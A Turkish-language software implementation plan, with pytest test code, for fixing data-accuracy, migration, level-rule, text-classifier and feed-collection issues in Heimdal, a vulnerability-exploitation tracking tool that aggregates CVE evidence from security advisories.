# Heimdal Genel İyileştirme Implementation Plan

> **For agentic workers:** REQUIRED SUB-SKILL: Use superpowers:subagent-driven-development or superpowers:executing-plans to implement this plan task-by-task. Steps use checkbox (`- [ ]`) syntax for tracking.

**Goal:** Denetimde bulunan yanlış/kaçan E3, güvenlik, bildirim, arayüz ve tanım hatalarını, mevcut mimariyi değiştirmeden düzeltmek.

**Architecture:** Altı faz, her faz tek başına yayımlanabilir. Önce verinin doğruluğu (Faz 1), sonra dışarıya açık güvenlik (Faz 2), bildirimler (Faz 3), kaynaklar (Faz 4), motor ve dağıtım (Faz 5), arayüz ve belgeler (Faz 6). Yeni dosya yalnızca iki yerde açılır: `collectors/circl_kev.py` ve `core/vendors.py`.

**Tech Stack:** Python 3.14, FastAPI, SQLite (WAL), requests, pywebpush, vanilla JS, pytest, Node 22 (JS testleri), systemd + Caddy.

**Spec:** [docs/superpowers/specs/2026-12-28-heimdal-denetim-bulgulari.md](../specs/2026-12-28-heimdal-denetim-bulgulari.md). Görevlerdeki `A1`, `B3` gibi numaralar oradaki bulgulardır.

## Global Constraints

- Seviye yalnızca yüksek güvenli kanıtın en güçlü türünden gelir; skor, gündem veya bağlam seviyeyi değiştirmez.
- Onarım ve göçler bildirim üretmez: `recompute(..., emit_events=False)` ya da `notified=1`.
- Her tek seferlik onarım `feed_items('heimdal', '<ad>:1')` işaretiyle bir kez çalışır (mevcut `audit-repair:1` deseni).
- Yeni bağımlılık eklenmez; `requirements.txt` sürümleri sabitlenmez.
- Arayüz metni, yorum ve hata mesajları Türkçe; mevcut dosyaların üslubu korunur.
- Reddedilenler eklenmez: RSS, Discord/Slack, dışa aktarma, haftalık özet, parola, PWA, dış uptime, 0-100 puan, robots.txt, envanter, SSVC ağacı, aktif doğrulama.
- Testler ağa çıkmaz ve `data/` klasörüne dokunmaz (`tests/conftest.py` yalıtımı).
- Her görev sonunda tüm testler geçer: `.venv/bin/python -m pytest -q`. Başlangıç: 457 geçti.
- Her görev tek commit; mesaj Türkçe, sonunda `Co-Authored-By: Claude Opus 5.6 <noreply@anthropic.com>`. Push yapılmaz.
- README'nin anlattığı bir davranış değişiyorsa README aynı commit'te güncellenir.

## Kararlar (varsayılanlar)

Plan aşağıdaki varsayılanlarla yazıldı. Değiştirmek istediğini söylersen yalnızca yanındaki görev değişir.

| No | Soru | Varsayılan | Görev |
|---|---|---|---|
| K1 | Yanlış seviyedeki eski kayıtlar düzelirken bildirim gitsin mi? | Hayır, sessiz | 1 |
| K2 | CVE vermeyen dört haber kaynağı | BleepingComputer ve SecurityWeek'te yalnızca başlığı sömürü/0-day içeren yazıların sayfası okunur; The Record ve Help Net Security kaldırılır | 7 |
| K3 | MSRC "Exploited:Yes"i geri çekerse | Kanıt silinir, seviye düşer | 7 |
| K4 | CVE kaydından önce yayımlanmış PoC | "0-day" denmez, "CVE kaydından önce" yazılır; ilk açıklama tanımı değişmez | 26, 28 |
| K5 | "Tek kaynak" tanımı | Kurum grubu (radardaki tanım) | 26 |
| K6 | Metasploit `auxiliary/dos` modülü (yalnızca buna dayanan 88 CVE) | E2 yerine E1 | 16 |
| K7 | 15 dakikalık "Heimdal aktif" mesajı | Aynen kalır | – |
| K8 | Yalnız VulnCheck'e dayanan E3 bildirimi | Gider; "resmî doğrulama yok" satırı eklenir | 12 |
| K9 | CVE Program'da kaydı olmayan (👻) CVE bildirimi | Gider; uyarı satırı eklenir | 12 |
| K10 | Herkese açık modda ayar önceliği | Ortam değişkeni veritabanından önce | 23 |
| K11 | VAPID anahtarı yedeğe girsin mi? | Evet, ayrı dosya olarak (izin 600) | 23 |
| K12 | Geri yüklemeden sonraki ilk tur | Sessiz | 23 |
| K13 | Hazır görünüm seçilince üretici ve arama | Korunur | 27 |
| K14 | Tam CVE araması seviye filtresini yok saysın mı? | Evet | 25 |
| K15 | Yerel `/docs` sayfası | Kapatılır (bugün zaten çalışmıyor) | 9 |

Bu planda olmayan yeni özellik fikri: zaten E3 olan bir CVE sonradan CISA veya üretici tarafından doğrulanırsa tek seferlik bildirim.

## Review Focus

1. **Süreç herhangi bir commit'ten sonra ölür (deploy, watchdog).** Kanıt ile seviye uyumsuz kalmamalı, bekleyen bildirim kaybolmamalı. → Görev 1, 2, 10
2. **Kaynak 200 döner ama içerik eksik, boş ya da biçimi değişmiştir.** Mevcut kanıt silinmemeli, durum "ok" görünmemeli. → Görev 6, 17, 21
3. **Yeni kurallar mevcut veritabanında ilk kez çalışır.** Binlerce kayıt yeniden okunurken toplu bildirim gitmemeli. → Görev 7 (`test_first_reread_after_upgrade_is_silent`), 17
4. **Aynı anda iki yazar (tarama, bot, push aboneliği).** "database is locked" oluşmamalı, mesaj iki kez gitmemeli. → Görev 10, 15
5. **Eski bağlantı ve kayıtlı filtre (URL, `localStorage`) yeni sürümde açılır.** Arayüz kilitlenmemeli, anlaşılır bir listeye düşmeli. → Görev 27

---

# Faz 1: Verinin doğruluğu

### Task 1: Yazma hatasında geri alma ve seviye onarımı (A1, A2; K1)

**Files:**
- Modify: `core/exploitability.py`, `collectors/base.py:112-148`, `core/scanner.py:88-140`, `core/maintenance.py:56-75`
- Test: `tests/test_integrity.py` (yeni)

**Interfaces:**
- Produces: `exploitability.repair_levels(conn) -> list[str]` (seviyesi düzeltilen CVE'ler; commit etmez). Sonraki görevler bunu güvence olarak kullanır.

- [ ] **Step 1: Başarısız testleri yaz**

```python
import pytest
from collectors.base import Collector
from core import db, exploitability, maintenance, notifier
from core.scanner import Scanner

CVE = "CVE-2026-1000"

class Boom(Collector):
    name, label, snapshot, fail = "boom", "Boom", False, True
    def collect(self): return [{"cve": CVE, "kind": "active", "url": "u"}]
    def after_sync(self, conn, records):
        if self.fail: raise RuntimeError("yazma hatası")
        return set()

class Fine(Collector):
    name, label, snapshot = "fine", "Fine", False
    def collect(self): return [{"cve": "CVE-2026-1001", "kind": "poc", "url": "u"}]

@pytest.fixture
def dbx(tmp_path, monkeypatch):
    monkeypatch.setattr(db, "DB_PATH", tmp_path / "t.db")
    monkeypatch.setattr(notifier, "dispatch", lambda conn: {"status": "ok"})
    c = db.connect()
    for n in ("boom", "fine"): db.set_source_state(c, n, "ok")
    c.commit()
    return c

def test_store_failure_rolls_back_and_recovers(dbx):
    boom = Boom()
    Scanner([boom, Fine()]).scan(force=True)
    assert dbx.execute("SELECT COUNT(*) FROM evidence WHERE source='boom'").fetchone()[0] == 0
    assert dbx.execute("SELECT status FROM source_state WHERE source='boom'").fetchone()[0] == "error"
    boom.fail = False
    Scanner([boom, Fine()]).scan(force=True)
    assert dbx.execute("SELECT e_level FROM vulns WHERE cve_id=?", (CVE,)).fetchone()[0] == 3
    assert dbx.execute("SELECT COUNT(*) FROM events WHERE cve_id=? AND kind='level'", (CVE,)).fetchone()[0] == 1

def test_repair_levels_is_silent(dbx):
    db.add_evidence(dbx, CVE, "cisa_ssvc", "poc", "u")
    assert exploitability.repair_levels(dbx) == [CVE]
    assert dbx.execute("SELECT e_level FROM vulns WHERE cve_id=?", (CVE,)).fetchone()[0] == 1
    assert dbx.execute("SELECT COUNT(*) FROM events").fetchone()[0] == 0
    assert exploitability.repair_levels(dbx) == []

def test_maintenance_repairs_level_mismatch(dbx):
    db.add_evidence(dbx, CVE, "cisa_kev", "active", "u"); dbx.commit()
    assert maintenance.run_if_due(dbx)["repaired_levels"] == 1
```

- [ ] **Step 2: Başarısız olduklarını gör:** `.venv/bin/python -m pytest tests/test_integrity.py -q` → 3 failed
- [ ] **Step 3: `repair_levels(conn)` yaz.** Tek SQL ile `vulns.e_level` ile yüksek güvenli kanıttan gelen seviyeyi (`active`=3, `weaponized`=2, `poc`=1, yoksa 0) karşılaştır; farkları `recompute(conn, cves, emit_events=False, source="onarım")` ve `refresh_speed`'e ver; sayı 0 değilse `log.warning` ile adet ve ilk 10 CVE'yi yaz.
- [ ] **Step 4: `Collector.run` yazma aşamasını koru.** `add_evidence` döngüsünden `set_source_state`'e kadar olan bölümü `_store(self, conn, records, first_run) -> dict` metoduna taşı; `run` bunu `collect()` ile aynı hata yolundan geçirsin: `rollback` → `error` durumu → `commit` → `{"status": "error", …}`.
- [ ] **Step 5: `Scanner.scan` genel `except` bloğu** (`run`'ı ezen kaynaklar için) aynı üç adımı uygulasın.
- [ ] **Step 6: Onarımı bağla.** `Scanner.loop` ilk turdan önce bir kez, `maintenance.run_if_due` günde bir çağırsın; sonuç `done["repaired_levels"]`. Açılıştaki hata taramayı engellemesin (logla, devam et).
- [ ] **Step 7: Testler geçsin:** `.venv/bin/python -m pytest -q`
- [ ] **Step 8: Commit:** `git commit -m "Yarım yazılan tur geri alınır; seviyesi kanıtıyla uyuşmayan CVE'ler onarılır"`

### Task 2: Ara commit'ten önce seviye hesabı ve unutulan CVE'ler (A1, A3, A11)

**Files:**
- Modify: `collectors/cvelist.py:219-275`, `collectors/circl.py:118-182`, `collectors/vulnrichment.py:80-119`
- Test: `tests/test_integrity.py`

**Interfaces:**
- Consumes: `recompute`, `refresh_speed`.
- Produces: `feed_items('cvelist', 'retry:<CVE>')` satırları: okunamayan delta CVE'leri.

- [ ] **Step 1: Başarısız testleri yaz**

```python
from collectors import cvelist

def _rec(cve, ssvc="active"):
    return {"cveMetadata": {"state": "PUBLISHED", "cveId": cve, "datePublished": "2026-12-01T00:00:00Z"},
            "containers": {"cna": {"descriptions": [{"lang": "en", "value": "x"}]},
                           "adp": [{"metrics": [{"other": {"type": "ssvc", "content": {
                               "timestamp": "2026-12-01T00:00:00Z", "options": [{"Exploitation": ssvc}]}}}]}]}}

def _mismatch(c):
    return c.execute("SELECT COUNT(*) FROM vulns v WHERE e_level != 3 AND EXISTS (SELECT 1 FROM evidence e"
                     " WHERE e.cve_id=v.cve_id AND e.kind='active' AND e.confidence='high')").fetchone()[0]

def test_cvelist_interrupted_run_keeps_levels_consistent(dbx, monkeypatch):
    for i in range(700): db.ensure_vuln(dbx, f"CVE-2020-{10000+i}")
    db.set_source_state(dbx, "cvelist", "ok"); dbx.commit()
    monkeypatch.setattr(cvelist.CveListCollector, "_delta_cves", lambda self, conn: set())
    n = iter(range(10_000))
    def fetch(cve): return cve, _rec(cve), None
    real = cvelist.store_parsed
    def store(conn, p, fresh=False):
        if next(n) == 620: raise KeyboardInterrupt
        real(conn, p, fresh)
    monkeypatch.setattr(cvelist, "_fetch", fetch); monkeypatch.setattr(cvelist, "store_parsed", store)
    with pytest.raises(KeyboardInterrupt): cvelist.CveListCollector().run(dbx)
    dbx.rollback()
    assert dbx.execute("SELECT COUNT(*) FROM evidence").fetchone()[0] > 0
    assert _mismatch(dbx) == 0

def test_cvelist_failed_delta_is_retried_after_cursor_advances(dbx, monkeypatch):
    db.set_source_state(dbx, "cvelist", "ok"); dbx.commit()
    deltas = iter([{CVE}, set()])
    monkeypatch.setattr(cvelist.CveListCollector, "_delta_cves", lambda self, conn: next(deltas))
    monkeypatch.setattr(cvelist, "_fetch", lambda c: (c, None, "429"))
    cvelist.CveListCollector().run(dbx)
    monkeypatch.setattr(cvelist, "_fetch", lambda c: (c, _rec(c), None))
    cvelist.CveListCollector().run(dbx)
    assert dbx.execute("SELECT e_level FROM vulns WHERE cve_id=?", (CVE,)).fetchone()[0] == 3
    assert dbx.execute("SELECT COUNT(*) FROM feed_items WHERE item_key LIKE 'retry:%'").fetchone()[0] == 0
```

  Aynı dosyaya: `test_cvelist_malformed_record_does_not_block_run` (açıklamada `value` yok → diğer kayıt işlenir, bozuk olan `retry:` satırı alır) ve `test_circl_kill_between_pages_keeps_levels` (`_pages` ikinci sayfada `KeyboardInterrupt`; birinci sayfadaki KEV kataloğu ve Shadowserver CVE'leri E3).
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: cvelist.** Tur 500'lük parçalara bölünür; her parçada kayıtlar yazılır, `recompute(parça & delta, emit_events=not first_run)`, `recompute(parça - delta, emit_events=False)`, `refresh_speed(parça)`, sonra `commit`. `retry:` CVE'leri tur başında `delta` kümesine katılır; okunursa veya 404 dönerse satır silinir. Kayıt başına `try/except`: ayrıştırma hatası `failed` sayılır ve `retry:` alır. `failed` 20'den ve okunanların %10'undan fazlaysa durum `warn`.
- [ ] **Step 4: circl.** Her sayfadan sonra, `commit`'ten önce o sayfanın `shadow` kümesi `_sync_shadowserver`'a, `touched` kümesi `recompute`'a verilir. `trend.compute` ve `prune_seen` sonda kalır.
- [ ] **Step 5: vulnrichment.** Her `commit_every` parçasında ve hata dalında `commit`'ten önce `recompute`; sondaki toplu hesap kalkar.
- [ ] **Step 6: Testler geçsin; commit:** `"Seviye her ara kayıtla birlikte hesaplanır; okunamayan CVE güncellemesi unutulmaz"`

### Task 3: Göç tek işlemde (A7)

**Files:** Modify `core/db.py` (`_migrate`, `connect`); Test `tests/test_integrity.py`

- [ ] **Step 1: Başarısız test**

```python
def test_interrupted_migration_resumes(tmp_path, monkeypatch):
    import sqlite3
    from core import trend
    p = tmp_path / "old.db"
    db.connect(p).close(); db._initialized.clear()
    raw = sqlite3.connect(p)
    raw.execute("DROP INDEX IF EXISTS ix_sightings_author"); raw.execute("ALTER TABLE sightings DROP COLUMN author")
    raw.execute("INSERT INTO vulns(cve_id, first_seen, updated) VALUES (?, 'x', 'x')", (CVE,))
    raw.execute("INSERT INTO sightings(uuid, cve_id, type, source, ts) VALUES ('u', ?, 'seen',"
                " 'https://infosec.exchange/@a/1', '2026-12-01T00:00:00Z')", (CVE,))
    raw.commit(); raw.close()
    with monkeypatch.context() as m:
        m.setattr(trend, "author_of", lambda s: 1 / 0)
        with pytest.raises(ZeroDivisionError): db.connect(p)
    c = db.connect(p)
    assert c.execute("SELECT COUNT(*) FROM sightings WHERE author IS NULL").fetchone()[0] == 0
    assert c.execute("SELECT 1 FROM sqlite_master WHERE name='ix_sightings_author'").fetchone()
```

- [ ] **Step 2: Başarısız olduğunu gör.**
- [ ] **Step 3:** `_migrate` gövdesi `BEGIN IMMEDIATE` ile başlasın, hatada `rollback` edip bağlantıyı kapatarak istisnayı yükseltsin, sonda tek `commit` yapsın. Çağırdığı yardımcılar `commit` ve `executescript` çağırmasın. İndeks oluşturma `added` koşulundan çıkarılıp koşulsuz `IF NOT EXISTS` olsun.
- [ ] **Step 4: Testler geçsin; commit:** `"Şema göçü tek işlemde: yarıda kesilirse baştan uygulanır"`

### Task 4: Seviye motoru kuralları (A4, A5, A6, A8, A9, A10)

**Files:** Modify `core/db.py` (`add_evidence`), `core/exploitability.py`, `core/provenance.py:56-78`; Test `tests/test_level_rules.py` (yeni, `dbx` fikstürünü `tests/test_integrity.py`'den alır)

- [ ] **Step 1: Başarısız testleri yaz**

```python
from core import db
from core.exploitability import already_reached, conflict_events, in_conflict, recompute
from core.provenance import group_of
from tests.test_integrity import CVE, dbx  # noqa: F401

def lvl(c): return c.execute("SELECT e_level FROM vulns WHERE cve_id=?", (CVE,)).fetchone()[0]
def kinds(c): return [r[0] for r in c.execute("SELECT kind FROM events WHERE cve_id=? ORDER BY id", (CVE,))]

def test_active_low_to_high_same_url_raises(dbx):
    db.add_evidence(dbx, CVE, "rapid7", "active", "u", confidence="low")
    assert db.add_evidence(dbx, CVE, "rapid7", "active", "u", "MDR gözlemi", confidence="high", seen_is_date=True)
    recompute(dbx, {CVE}); assert lvl(dbx) == 3

def test_suspicious_poc_not_repromoted_by_list(dbx):
    db.add_evidence(dbx, CVE, "poc_github", "poc", "u", confidence="low")
    assert not db.add_evidence(dbx, CVE, "poc_github", "poc", "u", confidence="high")
    recompute(dbx, {CVE}); assert lvl(dbx) == 0

def test_bootstrap_evidence_flap_not_notified(dbx):
    db.add_evidence(dbx, CVE, "metasploit", "weaponized", "u"); recompute(dbx, {CVE}, emit_events=False)
    dbx.execute("DELETE FROM evidence"); recompute(dbx, {CVE})
    db.add_evidence(dbx, CVE, "metasploit", "weaponized", "u", seen_is_date=True); recompute(dbx, {CVE})
    assert kinds(dbx) == ["drop", "restore"]

def test_exploitdb_migration_drop_does_not_mute_real_rise(dbx):
    db.ensure_vuln(dbx, CVE)
    dbx.execute("INSERT INTO events(cve_id, old_level, new_level, at, kind, source, notified)"
                " VALUES (?,2,1,?,'drop','exploitdb',1)", (CVE, db.now()))
    assert not already_reached(dbx, CVE, 2, db.now())

def test_drop_cancels_pending_notification_and_last_change(dbx):
    db.add_evidence(dbx, CVE, "poc_github", "poc", "u", seen_is_date=True); recompute(dbx, {CVE})
    dbx.execute("UPDATE evidence SET confidence='low'"); recompute(dbx, {CVE})
    assert dbx.execute("SELECT COUNT(*) FROM events WHERE notified=0").fetchone()[0] == 0
    assert dbx.execute("SELECT last_change FROM vulns WHERE cve_id=?", (CVE,)).fetchone()[0] is None

def test_correction_needs_high_confidence_active(dbx):
    db.add_evidence(dbx, CVE, "thehackernews", "active", "u", confidence="low")
    db.add_context(dbx, CVE, "certcc", "correction", "x", "c", "2026-12-01")
    assert not in_conflict(dbx, CVE)

def test_conflict_event_when_evidence_arrives_after_denial(dbx):
    db.set_source_state(dbx, "cisa_kev", "ok")
    db.add_context(dbx, CVE, "certcc", "denial", "x", "c", "2026-12-10")
    db.add_evidence(dbx, CVE, "cisa_kev", "active", "u", source_date="2026-12-01")
    recompute(dbx, {CVE}, source="cisa_kev"); assert "conflict" in kinds(dbx)

def test_groups_own_observation_and_vendor_citing_cisa():
    assert group_of("rapid7", "x — “Rapid7 MDR has observed exploitation; Cisco has confirmed it.”") == "Rapid7"
    assert group_of("fortinet", "x — “exploited in the wild, see CISA KEV”") == "Fortinet"
```

- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula**
  - `add_evidence`: `kind == "active"`, eski güven `low`, yeni `high` ise yükselme say (`kind, detail, confidence, first_seen, source_date` güncellenir, `True`). Eski güveni de seç. PoC'ta güven yükseltme yapma.
  - `already_reached`: son 14 gündeki `kind='drop' AND old_level >= ? AND source IS NOT 'exploitdb'` olaylarını da say.
  - `recompute` düşüşte: o CVE'nin `kind='level' AND notified=0 AND new_level > yeni` olaylarını `notified=1` yap; `last_change`'i `new_level <= yeni seviye` olan son `level` olayından (yoksa NULL) yeniden yaz.
  - `CONFLICT_SQL` düzeltme dalı: `v.e_level = 3`. `test_correction_is_conflict_regardless_of_date` geçmeye devam etmeli.
  - `recompute` sonunda, `emit_events` açıkken E3'e yeni çıkan CVE'ler için `refresh_speed` ve `conflict_events(conn, onlar, source)`.
  - `group_of`: `VENDOR_SOURCES` ve `rapid7` denetimi `_CITES_CISA`'dan önce.
- [ ] **Step 4: Testler geçsin; commit:** `"Seviye kuralları: güven yükselmesi, titreşim, aynı turda düşüş, çelişki ve kurum grubu"`

### Task 5: Metin sınıflandırıcı (B2, B3, B7, B9, B12)

**Files:** Modify `core/textclass.py`; Test `tests/fixtures/classifier_corpus.json`, `tests/test_textclass.py`

**Interfaces:**
- Produces: `classify_per_cve(text, cves, max_page_level=3, fn=classify)` imzası değişmez; `max_page_level=99` "tek konulu bülten" demektir. `NOT_A_CLAIM` (regex): iddia olmayan ama resmî yalanlama da sayılmayan cümleler.

- [ ] **Step 1: Başarısız testleri yaz**

```python
import pytest
from core.textclass import classify, classify_per_cve, denial, strip_html

@pytest.mark.parametrize("text", [
    "This vulnerability has never been exploited in the wild.",
    "None of these vulnerabilities have been exploited in the wild.",
    "Neither vulnerability has been exploited in the wild.",
    "It is unlikely that this has been exploited in the wild.",
    "Acme has not received any reports of this being exploited in the wild.",
    "We do not have any evidence that this was exploited.",
    "We haven't seen active exploitation.", "We aren't aware of active exploitation.",
    "The flaw cannot be actively exploited remotely.",
    "This bug was exploited at Pwn2Own Ireland.",
    "Cette vulnérabilité n'est pas activement exploitée.",
    "Aucun cas d'exploitation active n'est connu.",
    "L'éditeur n'a pas encore connaissance d'exploitation active.",
    "Le CERT-FR anticipe une exploitation active.",
    "There is no public PoC available.", "PoC code has not been published.",
    strip_html("It hasn&#8217;t been exploited in the wild."),
])
def test_not_a_claim(text): assert classify(text)[0] is None

@pytest.mark.parametrize("text", [
    "This flaw, which could allow RCE, is being actively exploited in the wild.",
    "It allows crafted requests.This vulnerability was found being exploited in the wild. If customer has logs, check them.",
    "Google is aware that exploits for CVE-2024-7971 and CVE-2024-7965 exist in the wild.",
    "Exploitation in the wild has been observed.", "Exploitation has been confirmed.",
    "Attackers are actively exploiting CVE-2026-1234.",
])
def test_is_a_claim(text): assert classify(text)[0] == "active"

def test_hypothetical_still_ignored():
    assert classify("If exploited in the wild, this could be severe.")[0] is None
    assert classify("Apply updates to prevent active exploitation.")[0] is None
    assert classify("allowing attackers exploiting another XSS vulnerability to obtain cookies")[0] is None

def test_pwn2own_is_not_a_denial(): assert denial("This bug was exploited at Pwn2Own Ireland.")[0] is None

def test_singular_reference_binds_to_previous_cve():
    a, b = "CVE-2026-88779", "CVE-2026-88771"
    r = classify_per_cve(f"Correctifs pour {b}. Nouvelle vulnérabilité {a}. La CISA indique que cette vulnérabilité"
                         " est activement exploitée.", {a, b})
    assert r[a][0] == "active" and r[b][0] is None
```

  Aynı cümleler `classifier_corpus.json`'a da mevcut biçimiyle eklenir.
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula**
  - `_SENT`: noktalama ile bitişik büyük harfli cümle başlangıcında da böl (`This|The|These|We|If|In|It|An?|At|Users|Customers`); sürüm numarası ve alan adında bölme.
  - `NEGATION`: gerçek yalanlama kalıpları (`never been`, `none of`, `neither`, `not received any reports`, `do not have any evidence`, `haven't seen`, `aren't aware`, `n'est pas`, `ne semble pas`, `aucun cas`, `n'a pas encore connaissance`).
  - `NOT_A_CLAIM`: `pwn2own`, `anticipe`, `unlikely`, `cannot be … exploited`, `no public PoC`, `PoC … has not been published`; `classify` atlar, `denial` kullanmaz.
  - `HYPOTHETICAL`: yalnızca sömürü ifadesinden önce ve arada `, ; :` ya da `and/but/which/that` ile ayrılmamışsa geçerli; `if/whether/sans mention` cümlede eşleşmeden önceyse her durumda geçerli.
  - `ACTIVE`: CVE listesi kabul eden "exploits for … exist in the wild", "exploitation … has (already) been observed/confirmed/detected/occurred", "(attackers|threat actors|hackers) are (now|currently|actively) exploiting".
  - `strip_html`: `html.unescape`; kıvrık kesme işareti `'` yapılır.
  - `classify_per_cve` kısa dalı: cümle CVE adı vermiyor ve "this vulnerability / cette vulnérabilité" diyorsa, önceki cümle tek CVE anıyorsa yalnızca ona uygula.
- [ ] **Step 4: Gerileme denetimi.** `.venv/bin/python -m pytest tests/test_textclass.py tests/test_classifier_corpus.py tests/test_audit_fixes.py tests/test_sources.py tests/test_vulnradar_features.py -q` → hepsi geçer.
- [ ] **Step 5: Commit:** `"Sınıflandırıcı: olumsuz kalıplar, yan cümle varsayımı, bitişik cümle, çoklu CVE"`

### Task 6: Bülten toplayıcıları doğru CVE'ye yazar (B1, B4, B6, B9, B10)

**Files:** Modify `collectors/feeds.py`, `core/db.py` (tek seferlik onarım); Test `tests/test_feeds_accuracy.py` (yeni)

**Interfaces:** Consumes: Task 5 `classify_per_cve(..., max_page_level=99)`.

- [ ] **Step 1: Başarısız testleri yaz**

```python
from unittest import mock
from collectors import feeds

C = "CVE-2026-138046"
TABLE = ("| Exploitation | Date | Référence | Confiance |\n|---|---|---|---|\n"
         "| Publication d'une preuve de concept | 12/12/2026 | x | y |")

def test_certfr_table_header_row_is_not_exploitation():
    assert feeds.certfr_table(TABLE, {C})[C][0] == "poc"

def test_certfr_exploitation_row_still_active():
    t = "| Type | Date |\n|---|---|\n| Exploitation | Depuis novembre 2026 |"
    assert feeds.certfr_table(t, {C})[C][0] == "active"

def test_cisco_named_cves_only(monkeypatch):
    ids = [f"CVE-2026-2012{i}" for i in (2, 6, 8, 9)]
    note = ("The Cisco PSIRT is not aware of any malicious use of CVE-2026-20126 and CVE-2026-20129. "
            "The Cisco PSIRT is aware of active exploitation of CVE-2026-20128 and CVE-2026-20122 only.")
    doc = {"document": {"notes": [{"title": "Exploitation and Public Announcements", "text": note}]},
           "vulnerabilities": [{"cve": c} for c in ids]}
    monkeypatch.setattr(feeds.http, "get", lambda *a, **k: mock.Mock(json=lambda: doc))
    _, per, _, _ = feeds.CiscoCollector().process({"guid": "https://x/cisco-sa-1", "description": ""})
    assert {c for c, r in per.items() if r[0] == "active"} == {"CVE-2026-20122", "CVE-2026-20128"}

def test_ivanti_cves_from_links():
    body = ('<a href="https://forums.ivanti.com/s/article/X-CVE-2026-104935">EPMM</a> We are aware of a limited'
            ' number of customers whose solution has been exploited.')
    cves, per, _, _ = feeds.IvantiCollector().process({"title": "Update", "description": body, "link": ""})
    assert cves == {"CVE-2026-104935"} and per["CVE-2026-104935"][0] == "active"
```

  Ayrıca `test_feed_warns_when_raw_has_cve_but_none_extracted` (ham gövdede CVE var, `process` boş küme → kaynak durumu `warn`) ve `test_repair_removes_certfr_header_evidence` (`detail` içinde "Exploitation | Date |" olan `certfr` kanıtı göçte silinir, seviye düşer, `notified=0` olay yok).
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula**
  - `certfr_table`: hemen altında `|---|` satırı olan satır başlıktır, atlanır; `exploitation` satırında ikinci hücrede rakam aranır.
  - Fortinet, Cisco, Palo Alto `process`: `classify(text)` yerine `classify_per_cve(text, cves, max_page_level=99)`; yalanlama da aynı sınırla (`self.page_level = 99` sınıf alanı, `collect` içindeki `fn=denial` çağrısı bunu kullanır). CERT-FR `/alerte/` adresleri de 99; avis ve haberler 3 kalır.
  - Ivanti: CVE'ler ham HTML'den (`href` dahil), sınıflama temiz metinden.
  - `FeedCollector.collect`: ham `description`/`title` CVE içerdiği hâlde `process` boş dönen öğeleri say; varsa `_item_errors`'ı artırmadan durum `warn` ve mesaj "N öğede CVE okunamadı".
  - `core/db.py`: `_repair_certfr_headers(conn)`, işaret `certfr-header:1`.
- [ ] **Step 4: Testler geçsin; commit:** `"Bültenler: sömürü beyanı yalnızca adı geçen CVE'ye yazılır; CERT-FR başlığı ve Ivanti bağlantıları"`

### Task 7: Güncellenen bültenlerin yeniden okunması (B5, B8, B11, B13; K2, K3)

Task 5 ve 6'dan sonra yapılır; yoksa eski bültenler hatalı kurallarla yeniden işlenir.

**Files:** Modify `collectors/feeds.py`, `collectors/msrc.py`, `collectors/apple.py`, `collectors/android.py`, `collectors/__init__.py`, `web/index.js` (`SRC`, `KIND`), `web/nasil.js`, `README.md`; Test `tests/test_feeds_accuracy.py`

**Interfaces:** Produces: `FeedCollector.reread_days: int = 0`; `item_key(item)` sonuna gövde özeti (`sha256(description)[:12]`) eklenir.

- [ ] **Step 1: Başarısız testleri yaz.** `_vendor_feed` yardımcısı her öğeye `<description>` olarak kendi metnini de koyacak biçimde genişletilir; yoksa gövde özeti hiç değişmez.

```python
from core import db
from collectors import android
from tests.test_integrity import dbx  # noqa: F401
from tests.test_vulnradar_features import _vendor_feed

A = "CVE-2026-0100"   # _vendor_feed öğelerinin CVE'si

def test_feed_item_reprocessed_when_body_changes(dbx):
    db.set_source_state(dbx, "fortinet", "ok")
    _vendor_feed([("a", "2026-12-01", "A flaw was fixed.")]).run(dbx)
    _vendor_feed([("a", "2026-12-01", "A flaw was fixed. It was exploited in the wild.")]).run(dbx)
    row = dbx.execute("SELECT kind, source_date FROM evidence WHERE cve_id=?", (A,)).fetchone()
    assert row["kind"] == "active" and row["source_date"] == db.now()[:10]   # eklenme günü, yayın günü değil

def test_first_reread_after_upgrade_is_silent(dbx):
    db.set_source_state(dbx, "fortinet", "ok")
    f = _vendor_feed([("a", "2026-12-20", "It was exploited in the wild.")])
    dbx.execute("INSERT INTO feed_items(source, item_key, seen_at) VALUES ('fortinet', 'a|2026-12-20', 'x')")
    f.run(dbx)
    assert dbx.execute("SELECT e_level FROM vulns WHERE cve_id=?", (A,)).fetchone()[0] == 3
    assert dbx.execute("SELECT COUNT(*) FROM events WHERE notified=0").fetchone()[0] == 0

def test_android_old_url_format():
    html = '<a href="/docs/security/bulletin/2025-12-01">x</a><a href="/docs/security/bulletin/2026/2026-01-01">y</a>'
    assert len(android.bulletin_links(html)) == 2
```

  Ayrıca:
  - `test_certfr_recent_items_reread`: 10 günlük öğe, ikinci turda besleme 304 olsa da JSON'u yeniden okunur; kanıt tarihi ilgili `revisions[].revision_date`.
  - `test_msrc_bulk_update_all_processed`: aynı anda değişen 9 belge iki turda tamamen okunur (tur sınırı 6, son 3 ay her zaman dahil).
  - `test_msrc_exploited_no_removes_evidence`: okunan belgede "Exploited:No" olan CVE'nin `msrc` kanıtı silinir; belgede hiç geçmeyen CVE'ye dokunulmaz.
  - `test_apple_window_by_date`: son 45 günün bültenleri (en az 25, en çok 80).
- [ ] **Step 2: Başarısız olduklarını gör.**
- [ ] **Step 3: Uygula**
  - Eski biçimli anahtarı (`guid|tarih`) kayıtlı olan öğe ilk kez yeni anahtarla işlenirken kanıtı yazılır ama o CVE'ler `emit_events=False` ile hesaplanır. Bunun için toplayıcı `self._silent: set[str]` doldurur; `Collector._store` `touched & _silent` için sessiz `recompute` çağırır.
  - Öğenin aynı `guid`'le daha önce işlenmiş başka sürümü varsa `source_date` olarak `claim_date(cve, url, yayın tarihi)` kullanılır.
  - `reread_days = 30`: `certfr`, `jpcert`; en çok 6 saatte bir. Periyot işareti `feed_items(source, 'reread:<ISO>')`.
  - MSRC: `feed_items('msrc', 'doc:<ID>|<CurrentReleaseDate>')`; görülmemişler en yeniden eskiye, turda en fazla 6.
  - Haberler (K2): `NewsCollector.page_title = re.compile(r"exploit|zero[- ]day|0-day|KEV", re.I)`; başlığı uyan ve özetinde CVE olmayan öğenin sayfası (`ITEM_MAX_BYTES`, yalnızca kaynağın kendi alan adı) okunur. The Record ve Help Net Security toplayıcıları, etiketleri ve belge satırları silinir; mevcut düşük güvenli kanıtları kalır.
